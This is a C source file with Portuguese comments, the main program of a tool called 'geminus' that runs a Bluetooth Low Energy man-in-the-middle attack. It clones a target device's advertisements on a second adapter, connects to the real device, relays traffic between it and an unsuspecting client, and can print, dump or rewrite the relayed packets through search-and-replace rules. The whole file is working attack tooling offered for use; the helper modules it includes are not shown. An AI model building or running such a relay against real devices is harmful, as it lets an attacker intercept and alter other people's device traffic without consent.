#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <unistd.h>
#include <bluetooth/bluetooth.h>
#include <bluetooth/l2cap.h>
#include "geminus.h"
#include "anuncio.h"
#include "relay.h"
#include "intercept.h"

static volatile int parar = 0;
static void sig(int s) { (void)s; parar = 1; }

static EstadoRelay estado;

static void uso(const char *p) {
    printf(
        "geminus v" GEMINUS_VERSAO "\n\n"
        "relay BLE transparente entre um dispositivo real e um cliente\n\n"
        "          [cliente legítimo]\n"
        "                 |\n"
        "           hci1 (clone)\n"
        "                 |   <-- geminus no meio\n"
        "           hci0 (real)\n"
        "                 |\n"
        "          [dispositivo alvo]\n\n"
        "uso: %s -a <addr_alvo> [opcoes]\n\n"
        "  -a <addr>      BD_ADDR do dispositivo real (obrigatorio)\n"
        "  -0 <N>         hci do lado central, conecta no alvo (padrao: 0)\n"
        "  -1 <N>         hci do lado peripheral, anuncia clone (padrao: 1)\n"
        "  -i             modo interceptacao: imprime PDUs no terminal\n"
        "  -r <arquivo>   regras de rewrite (hex_busca -> hex_subs, uma por linha)\n"
        "  -p <arquivo>   dump de PDUs em formato binario\n"
        "  -t <segundos>  timeout pra aguardar cliente (padrao: 60)\n\n"
        "ex: %s -a AA:BB:CC:DD:EE:FF -i\n"
        "    %s -a AA:BB:CC:DD:EE:FF -r regras.txt -p dump.bin\n\n",
        p, p, p
    );
}

int main(int argc, char *argv[]) {
    char *addr_str   = NULL;
    int hci_c        = 0;
    int hci_p        = 1;
    int interceptar  = 0;
    char *arq_regras = NULL;
    char *arq_dump   = NULL;
    int timeout_cli  = 60;

    for (int i = 1; i < argc; i++) {
        if      (strcmp(argv[i], "-a") == 0 && i+1 < argc) addr_str   = argv[++i];
        else if (strcmp(argv[i], "-0") == 0 && i+1 < argc) hci_c      = atoi(argv[++i]);
        else if (strcmp(argv[i], "-1") == 0 && i+1 < argc) hci_p      = atoi(argv[++i]);
        else if (strcmp(argv[i], "-i") == 0)                interceptar = 1;
        else if (strcmp(argv[i], "-r") == 0 && i+1 < argc) arq_regras = argv[++i];
        else if (strcmp(argv[i], "-p") == 0 && i+1 < argc) arq_dump   = argv[++i];
        else if (strcmp(argv[i], "-t") == 0 && i+1 < argc) timeout_cli = atoi(argv[++i]);
        else if (strcmp(argv[i], "-h") == 0) { uso(argv[0]); return 0; }
    }

    if (!addr_str) { uso(argv[0]); return 1; }

    signal(SIGINT, sig); signal(SIGTERM, sig);

    printf(BOLD C "geminus v" GEMINUS_VERSAO RST "\n\n");
    printf("  alvo  : %s  (hci%d)\n", addr_str, hci_c);
    printf("  clone : hci%d\n\n", hci_p);

    /* captura advertising data do alvo pra clonar */
    uint8_t adv_data[31]  = {0};
    uint8_t scan_rsp[31]  = {0};
    int     adv_len       = 0;
    int     scan_rsp_len  = 0;

    bdaddr_t alvo_ba;
    str2ba(addr_str, &alvo_ba);
    uint8_t alvo_addr[6];
    memcpy(alvo_addr, &alvo_ba, 6);

    if (anuncio_capturar(hci_c, alvo_addr, adv_data, &adv_len,
                         scan_rsp, &scan_rsp_len, 10) != 0) {
        fprintf(stderr, R "[!] nao capturou advertising data do alvo\n" RST);
        fprintf(stderr, DIM "    dispositivo esta anunciando? esta no alcance?\n" RST);
        return 1;
    }

    /* conecta no dispositivo real */
    memset(&estado, 0, sizeof(estado));
    estado.hci_central    = hci_c;
    estado.hci_peripheral = hci_p;
    estado.mtu            = ATT_DEFAULT_MTU;
    memcpy(estado.addr_alvo, alvo_addr, 6);

    estado.sock_central = socket(AF_BLUETOOTH, SOCK_SEQPACKET, BTPROTO_L2CAP);
    if (estado.sock_central < 0) { perror("socket central"); return 1; }

    struct sockaddr_l2 dst = {0};
    dst.l2_family      = AF_BLUETOOTH;
    dst.l2_bdaddr_type = BDADDR_LE_PUBLIC;
    dst.l2_cid         = htobs(ATT_CID);
    str2ba(addr_str, &dst.l2_bdaddr);

    printf("[*] conectando no dispositivo real...\n");
    if (connect(estado.sock_central, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        dst.l2_bdaddr_type = BDADDR_LE_RANDOM;
        if (connect(estado.sock_central, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
            perror(R "[!] connect" RST);
            return 1;
        }
    }
    printf(G "[+] conectado no alvo\n" RST);

    /* anuncia o clone e aguarda o cliente conectar */
    uint8_t clone_addr[6] = {0};
    anuncio_iniciar(hci_p, adv_data, adv_len, scan_rsp, scan_rsp_len, clone_addr);

    estado.sock_peripheral = anuncio_aguardar_conexao(hci_p, timeout_cli);
    if (estado.sock_peripheral < 0) {
        fprintf(stderr, R "[!] timeout: nenhum cliente conectou em %ds\n" RST, timeout_cli);
        anuncio_parar(hci_p);
        close(estado.sock_central);
        return 1;
    }

    anuncio_parar(hci_p);

    /* configura interceptacao se pedido */
    ConfigIntercept cfg;
    intercept_init(&cfg);

    if (arq_regras) intercept_carregar_regras(&cfg, arq_regras);
    if (arq_dump)   cfg.pcap = fopen(arq_dump, "wb");

    if (interceptar || arq_regras || arq_dump) {
        relay_set_callback(intercept_callback, &cfg);
        printf("[*] modo interceptacao ativo\n");
    }

    relay_iniciar(&estado);
    printf(G "[+] relay ativo — Ctrl+C pra parar\n\n" RST);

    /* loop principal: mostra stats e aguarda sinal */
    while (!parar && estado.rodando) {
        sleep(1);
        relay_imprimir_stats(&estado);
    }

    printf("\n\n[*] encerrando...\n");
    relay_parar(&estado);
    intercept_fechar(&cfg);
    close(estado.sock_central);
    close(estado.sock_peripheral);

    printf("  c→p: %ld PDUs\n", estado.pdus_c2p);
    printf("  p→c: %ld PDUs\n", estado.pdus_p2c);

    return 0;
}
